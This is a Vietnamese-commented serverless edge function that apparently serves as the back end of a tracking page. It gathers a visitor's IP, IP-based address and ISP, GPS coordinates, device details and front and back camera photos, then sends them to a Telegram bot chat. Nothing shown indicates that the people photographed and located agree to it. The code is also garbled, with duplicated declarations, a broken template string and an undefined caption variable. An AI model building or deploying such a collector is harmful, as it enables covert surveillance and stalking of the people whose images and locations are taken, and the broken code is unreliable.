// api/tele-proxy.js
export const config = { runtime: "edge" };

export default async function handler(req) {
  const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  const THREAD_ID = Number(process.env.TELEGRAM_THREAD_ID);
  if (req.method !== "POST")
    return new Response("Method Not Allowed", { status: 405 });

  try {
    // 1. LẤY THÔNG TIN IP & ĐỊA CHỈ TỪ SERVER
    const userIP =
      req.headers.get("x-forwarded-for")?.split(",")[0] || "Unknown";
    const geoRes = await fetch(`https://freeipapi.com/api/json/${userIP}`);
    const geo = await geoRes.json();

    const lat = geo.latitude || "0";
    const lon = geo.longitude || "0";
    const address = `${geo.cityName || "Unknown"}, ${geo.regionName || "Unknown"}, ${geo.countryName || "Unknown"}`;

    // 2. NHẬN DỮ LIỆU TỪ CLIENT
    const contentType = req.headers.get("content-type") || "";
    let clientData = {};
    let formData = null;

    if (contentType.includes("multipart/form-data")) {
      formData = await req.formData();
      clientData = JSON.parse(formData.get("clientInfo") || "{}");
    } else {
      clientData = await req.json();
    }

    // 3. KIỂM TRA ĐIỀU KIỆN ẢNH (BẮT BUỘC PHẢI CÓ ẢNH MỚI GỬI)
    const hasFront = formData && formData.has("front");
    const hasBack = formData && formData.has("back");

    // Nếu KHÔNG có cả ảnh trước lẫn ảnh sau -> Bỏ qua, không gửi gì lên Telegram
    if (!hasFront && !hasBack) {
      return new Response(
        JSON.stringify({
          success: false,
          message: "No photo captured, skipped sending.",
        }),
        {
          status: 200,
          headers: { "Content-Type": "application/json" },
        },
      );
    }


const body = await req.json();
const clientData = body.clientData || {};

const lat = clientData.location?.lat;
const lon = clientData.location?.lon;
const accuracy = clientData.location?.accuracy;

const hasGPS =
  typeof lat === "number" &&
  typeof lon === "number" &&
  Number.isFinite(lat) &&
  Number.isFinite(lon) &&
  lat >= -90 &&
  lat <= 90 &&
  lon >= -180 &&
  lon <= 180;

const mapsURL = hasGPS
  ? `https://www.google.com/maps?q=${lat},${lon}`
  : "Không được cấp quyền GPS";

const message = `
🕒 Thời gian: ${clientData.time || "Unknown"}
📱 Thiết bị: ${clientData.device || "Unknown"}
🖥️ Hệ điều hành: ${clientData.os || "Unknown"}
🌍 IP công khai: ${userIP}
🏢 ISP: ${geo.asName || "Không xác định"}
🏙️ Địa chỉ theo IP: ${address}
🌎 Quốc gia theo IP: ${geo.countryName || "Không xác định"}
📍 Vĩ độ GPS: ${hasGPS ? lat : "Không có"}
📍 Kinh độ GPS: ${hasGPS ? lon : "Không có"}
🎯 Sai số GPS: ${Number.isFinite(accuracy) ? accuracy + " mét" : "Không xác định"}
📌 Google Maps: ${mapsURL}
`;

📸 Camera: ${clientData.camera || "✅ Đã chụp thành công"}

⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.
`.trim();

    // 5. GỬI ĐẾN TELEGRAM (Gửi Album ảnh kèm caption)
    const teleForm = new FormData();
    teleForm.append("chat_id", CHAT_ID);

    const media = [];

    if (hasFront) {
      media.push({
        type: "photo",
        media: "attach://front",
        caption: finalCaption,
      });
      teleForm.append("front", formData.get("front"));
    }

    if (hasBack) {
      // Nếu có ảnh trước rồi thì ảnh sau không cần gắn lại caption nữa
      media.push({
        type: "photo",
        media: "attach://back",
        caption: !hasFront ? finalCaption : undefined,
      });
      teleForm.append("back", formData.get("back"));
    }
    teleForm.append("chat_id", CHAT_ID);
    teleForm.append("message_thread_id", String(THREAD_ID));
    teleForm.append("media", JSON.stringify(media));

    const res = await fetch(
      `https://api.telegram.org/bot${TOKEN}/sendMediaGroup`,
      {
        method: "POST",
        body: teleForm,
      },
    );

    return new Response(await res.text(), { status: 200 });
} catch (err) {
  console.error("tele-proxy error:", err.name, err.message);

  return Response.json(
    { error: "Yêu cầu xử lý thất bại" },
    { status: 500 }
  );
}
}
